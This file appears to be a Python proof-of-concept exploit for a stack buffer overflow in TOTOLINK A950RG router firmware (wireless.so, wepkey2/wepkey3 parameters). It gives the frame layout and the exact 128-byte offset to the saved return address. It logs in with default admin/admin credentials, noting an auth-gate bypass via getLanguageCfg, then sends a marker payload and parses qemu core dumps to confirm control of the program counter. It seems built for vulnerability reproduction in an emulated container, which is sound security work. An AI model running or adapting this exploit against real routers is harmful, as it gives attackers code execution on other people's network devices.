#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-121599 -- TOTOLINK A950RG stack buffer overflow in
`setting/setWiFiMultipleConfig` and `setting/delWiFiMultipleConfig`
(lib/cste_modules/wireless.so @0x5C84 / @0x4DC4), parameters wepkey2 / wepkey3.

Target: TOTOLINK A950RG V4.1.2cu.5268_B20221104
Component: lib/cste_modules/wireless.so -- setWiFiMultipleConfig @ 0x5C84 and
           delWiFiMultipleConfig @ 0x4DC4 (MIPS32 LE, uClibc 0.9.33, non-PIE,
           no stack canary).  Both handlers are byte-identical apart from
           their entry address.
Reached via: POST /cgi-bin/cstecgi.cgi
             {"topicurl":"setting/setWiFiMultipleConfig", ...}
             lighttpd 1.4.20 -> cstecgi.cgi -> MQTT -> cste_sub -> wireless.so

The bug (verified statically from the firmware binary)
------------------------------------------------------
frame 0x110; char dest[68] at [sp+0x8c]; saved $ra at [sp+0x10c]
  -> saved $ra is 0x10c - 0x8c = 0x80 = 128 bytes past dest.

setWiFiMultipleConfig:
    wepkey2 = websGetVar(a2, "wepkey2", "")     0x5DFC  (stored [sp+0xE0])
    wepkey3 = websGetVar(a2, "wepkey3", "")     0x5E7C  (stored [sp+0xD4])
    doAction = atoi(websGetVar(a2, "doAction","0"))   0x5F0C..0x5F2C
    ...
    if (doAction == 1 || doAction == 2):         0x5FF0..0x5FF8
        len = strlen(wepkey2)
        if (len == 1) string_to_hex(dest, wepkey2)      0x6238
        else          strcpy(dest, wepkey2)             0x6250   <-- sink 1
    if (doAction == 1 || doAction == 3):         0x653C..0x6548
        len = strlen(wepkey3)
        if (len == 1) string_to_hex(dest, wepkey3)      0x6784
        else          strcpy(dest, wepkey3)             0x679C   <-- sink 2

delWiFiMultipleConfig is the same code, shifted:
    strcpy(dest, wepkey2) 0x5390,  strcpy(dest, wepkey3) 0x58DC
    (doAction gates identical: 1|2 -> wepkey2, 1|3 -> wepkey3).

The public gist's sample request uses `wifiIdx:"0"` and omits `doAction`
(atoi -> 0), so NEITHER copy block is executed and the request does not
crash.  It only reaches the sinks with doAction in {1,2,3} and a wifiIdx
of a multi-SSID band (verified dynamically: wifiIdx=2 + doAction=2).

After the copy the handler reads back several clobbered stack slots before
the epilogue: [sp+0xE0] (wepkey2 pointer, 0x6254), [sp+0xE4], [sp+0xD4]
(wepkey3 pointer, 0x67A0), [sp+0xD8], [sp+0xD0], [sp+0xDC] -- they are fed
to apmib_set(3/0x19/0x14/0xc/0x26/0x1e, ...) etc.  If the payload is a long
run of 'A' (0x41414141) the first of those dereferences crashes
BEFORE the function returns:
    pure 'A' * 120..127 -> SIGSEGV pc=0x2b2dd200 ra=0x00402db0
    (0x2b2dd200 is inside libcjson/libcstelib parsing the 0x41414141 key)
A marker that wants to reach the epilogue cleanly must therefore keep those
pointer slots valid -- or simply use a marker payload where the filler is
non-dangerous.  Here the measured clean PC-control payload is:

    wepkey2 = 'A' * 128 + 'BBBB'       (132 bytes, JSON-string-safe)

    [0..127]  'A'  -> fills dest + frame, lands on saved $ra with 0x41414141
    [128..131] 'BBBB' -> saved $ra = 0x42424242
    NUL terminator after the JSON string lands in [sp+0x110] (caller frame),
    so the overwritten $ra is used by the epilogue:
        lw $ra,0x10c($sp) ; jr $ra  -> pc == ra == 0x42424242 (PC control)
The 4-byte word at 128 is only 'B'*4 because the NUL terminator of the JSON
string also fills the saved $fp slot [sp+0x108] (offset 124) with 0x41414141;
observed at the marker core: fp == 0x41414141, pc == ra == 0x42424242.

This PoC:
  (1) session: unauth getLanguageCfg (whitelisted, sets /fw/var/kkkkkk so
      the auth gate is bypassed) + loginAuth admin/admin -> reads the live
      token from /fw/var/tmp/cookie_key via docker exec
  (2) baseline: short wepkey2 (16 B) -> HTTP 200, no new core (must NOT crash)
  (3) marker: wepkey2 = 128*'A' + 'BBBB' -> new qemu guest core
      /fw/core/qemu_cste_sub_*.core, parsed: signo==11,
      pc == ra == 0x42424242 -> PC control
  (4) corroboration (optional, best effort): same marker against
      delWiFiMultipleConfig (second handler), must give the same reading

Usage:
    python3 poc/cve_2026_121599.py --target 127.0.0.1:18102 \
        --container a950rg-121599

Exit code 0 only on PASS.  Last line of stdout is always
    REPRO_VERDICT: PASS|FAIL <evidence>
"""
import argparse
import json
import os
import socket
import struct
import subprocess
import sys
import time

CGI_PATH = "/cgi-bin/cstecgi.cgi"
TOPIC_SET = "setting/setWiFiMultipleConfig"
TOPIC_DEL = "setting/delWiFiMultipleConfig"
RA_OFFSET = 128           # dest[68] @ sp+0x8c .. saved $ra @ sp+0x10c
MARKER = 0x42424242       # 'BBBB'
CORES_DIR_IN_CONTAINER = "/fw/core"


# --------------------------------------------------------------------------
# network
# --------------------------------------------------------------------------
def parse_target(s, default_port=18102):
    host, port = s, default_port
    if "://" in host:
        host = host.split("://", 1)[1]
    if ":" in host and not host.startswith("["):
        h, p = host.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    return host, port


def http_post(host, port, body, timeout=12.0):
    """Raw-socket HTTP/1.0 POST (never goes through http_proxy)."""
    if isinstance(body, str):
        body = body.encode("latin1")
    req = (b"POST " + CGI_PATH.encode() + b" HTTP/1.0\r\n"
           b"Host: " + host.encode() + b"\r\n"
           b"Content-Type: text/plain\r\n"
           b"Connection: close\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n"
           b"\r\n" + body)
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    data = b""
    try:
        s.sendall(req)
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            data += c
    finally:
        s.close()
    status = data.split(b"\r\n", 1)[0].decode("latin1") if data else "<no response>"
    return status, data


# --------------------------------------------------------------------------
# container inspection (docker exec)
# --------------------------------------------------------------------------
def dexec(container, cmd, timeout=30):
    r = subprocess.run(["docker", "exec", container, "sh", "-c", cmd],
                       capture_output=True, timeout=timeout)
    return r.returncode, r.stdout.decode("latin1", "replace"), \
        r.stderr.decode("latin1", "replace")


def list_cores(container, cores_dir=None):
    """Basenames of qemu cste_sub guest cores (container /fw/core or host dir)."""
    if cores_dir and os.path.isdir(cores_dir):
        return set(x for x in os.listdir(cores_dir)
                   if x.startswith("qemu_cste_sub") and x.endswith(".core"))
    rc, out, _ = dexec(container, "ls -1 %s/qemu_cste_sub*.core 2>/dev/null"
                       % CORES_DIR_IN_CONTAINER)
    return set(os.path.basename(x.strip()) for x in out.splitlines() if x.strip())


def read_core(container, name, cores_dir=None, timeout=90):
    if cores_dir and os.path.isdir(cores_dir):
        with open(os.path.join(cores_dir, name), "rb") as f:
            return f.read()
    r = subprocess.run(["docker", "exec", container, "cat",
                        "%s/%s" % (CORES_DIR_IN_CONTAINER, name)],
                       capture_output=True, timeout=timeout)
    if r.returncode != 0:
        raise RuntimeError("docker exec cat failed: %s"
                           % r.stderr.decode("latin1", "replace"))
    return r.stdout


def read_token(container):
    rc, out, _ = dexec(container, "cat /fw/var/tmp/cookie_key 2>/dev/null")
    return out.strip()


# --------------------------------------------------------------------------
# qemu-user MIPS guest core parsing
# --------------------------------------------------------------------------
def parse_core(blob):
    """Return dict(signo, pc, ra, sp, fp, gpr) from the first NT_PRSTATUS.

    qemu-user MIPS32 core layout (same as verified for the sibling CVEs):
      word 0        si_signo
      words 24..55  GPRs r0..r31 (r29=sp at 53, r30=fp at 54, r31=ra at 55)
      word 58       pc
    """
    if blob[:4] != b"\x7fELF" or blob[4] != 1:
        raise ValueError("not an ELF32 core")
    e_phoff = struct.unpack_from("<I", blob, 28)[0]
    e_phentsize = struct.unpack_from("<H", blob, 42)[0]
    e_phnum = struct.unpack_from("<H", blob, 44)[0]
    for i in range(e_phnum):
        o = e_phoff + i * e_phentsize
        p_type, p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_flags, p_align = \
            struct.unpack_from("<IIIIIIII", blob, o)
        if p_type != 4:
            continue
        off, end = p_offset, p_offset + p_filesz
        while off < end:
            namesz, descsz, ntype = struct.unpack_from("<III", blob, off)
            off += 12
            off += (namesz + 3) & ~3
            desc = blob[off:off + descsz]
            off += (descsz + 3) & ~3
            if ntype == 1 and descsz >= 64 * 4:
                w = struct.unpack_from("<%dI" % (len(desc) // 4), desc, 0)
                gpr = list(w[24:24 + 32])
                return {"signo": w[0], "pc": w[58], "ra": gpr[31],
                        "sp": gpr[29], "fp": gpr[30], "gpr": gpr}
    raise ValueError("no NT_PRSTATUS note found in core")


# --------------------------------------------------------------------------
def make_body(topic, token, wepkey2, wepkey3="A", extra=None):
    """Exact JSON body sent to cstecgi.cgi (compact, literal bytes).

    The marker payload is pure 'A'/'B' -- no quote, backslash or NUL can
    appear in the JSON encoding, so json.dumps() is literal for it.
    """
    d = {"topicurl": topic, "wifiIdx": "2", "doAction": "2",
         "authMode": "OPEN", "encrypType": "WEP64", "keyFormat": "0",
         "ssid2": "guest", "wepkey2": wepkey2, "wepkey3": wepkey3,
         "token": token}
    if extra:
        d.update(extra)
    return json.dumps(d, separators=(",", ":")).encode("latin1")


def json_safe(s):
    b = s.encode("latin1")
    return all(0x20 <= c <= 0x7e and c not in (0x22, 0x5c, 0x00) for c in b)


def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-121599 TOTOLINK A950RG wireless.so overflow PoC")
    ap.add_argument("--target", default="127.0.0.1:18102",
                    help="host:port of the lighttpd exposing /cgi-bin/cstecgi.cgi")
    ap.add_argument("--container", default="a950rg-121599",
                    help="docker container name for core/session inspection")
    ap.add_argument("--cores-dir", default=None,
                    help="optional host dir holding the mounted guest cores "
                         "(default: read /fw/core inside the container)")
    ap.add_argument("--timeout", type=float, default=12.0,
                    help="socket timeout for the baseline request")
    ap.add_argument("--crash-timeout", type=float, default=9.0,
                    help="socket timeout for the crashing request")
    ap.add_argument("--core-wait", type=float, default=6.0,
                    help="how long to wait for the qemu guest core")
    ap.add_argument("--skip-del", action="store_true",
                    help="skip the delWiFiMultipleConfig corroboration")
    args = ap.parse_args()

    host, port = parse_target(args.target)
    ev = []
    ok = False

    # ---- container / session -------------------------------------------
    rc, _, _ = dexec(args.container, "true")
    can_inspect = (rc == 0)
    if not can_inspect:
        print("REPRO_VERDICT: FAIL cannot docker exec into %s "
              "(core inspection is required; HTTP alone is not evidence)"
              % args.container)
        return 1

    # getLanguageCfg is whitelisted and creates /fw/var/kkkkkk, after which
    # the cstecgi auth gate skips the token check; still send a real token.
    print("[0] session: unauth getLanguageCfg + loginAuth admin/admin")
    st, _ = http_post(host, port, b'{"topicurl":"setting/getLanguageCfg"}',
                      timeout=args.timeout)
    print("    getLanguageCfg: %s" % st)
    token = ""
    for _ in range(40):
        st, data = http_post(host, port,
                             b'{"topicurl":"setting/loginAuth","password":"admin"}',
                             timeout=args.timeout)
        if b"jump_page" in data:
            token = read_token(args.container)
            if token:
                break
        time.sleep(0.25)
    if not token:
        print("REPRO_VERDICT: FAIL could not obtain a session token")
        return 1
    print("    token: %s" % token)
    ev.append("token=%s.." % token[:8])

    # ---- 1) baseline: short key must NOT crash --------------------------
    baseline_ok = False
    print("[1] baseline: %s wepkey2=16*'A' (no crash expected)" % TOPIC_SET)
    cores_before = list_cores(args.container, args.cores_dir)
    body = make_body(TOPIC_SET, token, "A" * 16)
    try:
        st_b, data_b = http_post(host, port, body, timeout=args.timeout)
    except OSError as e:
        print("REPRO_VERDICT: FAIL baseline request failed (%s)" % e)
        return 1
    time.sleep(0.4)
    new_cores_b = list_cores(args.container, args.cores_dir) - cores_before
    baseline_ok = not new_cores_b
    print("    HTTP: %s (%d bytes) | new cores: %s"
          % (st_b, len(data_b), sorted(new_cores_b) or "none"))
    ev.append("baseline_16B=%s" % ("no-crash" if baseline_ok else "CRASHED"))

    # ---- 2) marker: 128*'A' + 'BBBB' -> saved $ra = 0x42424242 ----------
    payload = "A" * RA_OFFSET + "BBBB"
    marker_ok = False
    regs = None
    core_name = None
    print("[2] marker: %s wepkey2 = 128*'A' + 'BBBB' (132 B, json-safe=%s)"
          % (TOPIC_SET, json_safe(payload)))
    if not json_safe(payload):
        print("REPRO_VERDICT: FAIL marker payload is not JSON-string-safe")
        return 1
    cores_before = list_cores(args.container, args.cores_dir)
    body = make_body(TOPIC_SET, token, payload)
    try:
        st_c, data_c = http_post(host, port, body, timeout=args.crash_timeout)
    except OSError as e:
        st_c, data_c = "<connection reset: %s>" % e, b""
    print("    HTTP: %s" % st_c)

    deadline = time.time() + args.core_wait
    while time.time() < deadline:
        new = list_cores(args.container, args.cores_dir) - cores_before
        if new:
            core_name = sorted(new)[-1]
            break
        time.sleep(0.1)
    if core_name:
        print("[3] guest core: %s/%s" % (CORES_DIR_IN_CONTAINER, core_name))
        try:
            blob = read_core(args.container, core_name, args.cores_dir)
            regs = parse_core(blob)
        except Exception as e:  # noqa: BLE001
            print("    could not parse core: %s" % e)
            regs = None
        if regs:
            print("    signo=%d  pc=0x%08x  ra=0x%08x  sp=0x%08x  fp=0x%08x"
                  % (regs["signo"], regs["pc"], regs["ra"], regs["sp"],
                     regs["fp"]))
            ev.append("core=%s" % core_name)
            ev.append("signo=%d" % regs["signo"])
            ev.append("pc=0x%08x" % regs["pc"])
            ev.append("ra=0x%08x" % regs["ra"])
            marker_ok = (regs["signo"] == 11 and regs["ra"] == MARKER
                         and regs["pc"] == MARKER)
    else:
        print("    no new qemu cste_sub core appeared in %s"
              % (args.cores_dir or CORES_DIR_IN_CONTAINER))

    # wait for the entrypoint to bring cste_sub back before the next step
    restarted = False
    deadline = time.time() + 15
    while time.time() < deadline:
        try:
            std, _ = http_post(host, port,
                               b'{"topicurl":"setting/getLanguageCfg"}',
                               timeout=3)
        except OSError:
            std = ""
        if "200" in str(std):
            time.sleep(0.4)
            st2, d2 = http_post(host, port,
                                b'{"topicurl":"setting/loginAuth","password":"admin"}',
                                timeout=5)
            if b"jump_page" in d2:
                token = read_token(args.container) or token
                restarted = True
                break
        time.sleep(0.3)
    print("    cste_sub restarted: %s" % restarted)

    # ---- 4) corroboration: delWiFiMultipleConfig ------------------------
    del_ok = False
    if restarted and not args.skip_del:
        print("[4] corroboration: %s wepkey2 = 128*'A' + 'BBBB'"
              % TOPIC_DEL)
        cores_before = list_cores(args.container, args.cores_dir)
        body = make_body(TOPIC_DEL, token, payload)
        try:
            st_d, _ = http_post(host, port, body, timeout=args.crash_timeout)
        except OSError as e:
            st_d = "<connection reset: %s>" % e
        print("    HTTP: %s" % st_d)
        dcore = None
        deadline = time.time() + args.core_wait
        while time.time() < deadline:
            new = list_cores(args.container, args.cores_dir) - cores_before
            if new:
                dcore = sorted(new)[-1]
                break
            time.sleep(0.1)
        if dcore:
            try:
                dregs = parse_core(read_core(args.container, dcore,
                                              args.cores_dir))
                print("    core %s: signo=%d pc=0x%08x ra=0x%08x fp=0x%08x"
                      % (dcore, dregs["signo"], dregs["pc"], dregs["ra"],
                         dregs["fp"]))
                del_ok = (dregs["signo"] == 11 and dregs["ra"] == MARKER
                          and dregs["pc"] == MARKER)
                ev.append("del_core=%s" % dcore)
                ev.append("del_pc=0x%08x" % dregs["pc"])
                ev.append("del_ra=0x%08x" % dregs["ra"])
            except Exception as e:  # noqa: BLE001
                print("    could not parse del core: %s" % e)
        else:
            print("    no new core for the del handler")

    ok = baseline_ok and marker_ok
    if ok:
        print("REPRO_VERDICT: PASS authenticated POST %s (wepkey2 = 128*'A' + "
              "'BBBB', 132 B) overflowed dest[68] in wireless.so "
              "setWiFiMultipleConfig and took over saved $ra: cste_sub "
              "SIGSEGV, pc==ra==0x42424242; baseline 16 B did not crash; "
              "delWiFiMultipleConfig corroboration=%s (%s)"
              % (TOPIC_SET, "PASS" if del_ok else "not-confirmed",
                 "; ".join(ev)))
    else:
        print("REPRO_VERDICT: FAIL stack overflow / PC control not confirmed "
              "(%s)" % "; ".join(ev))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
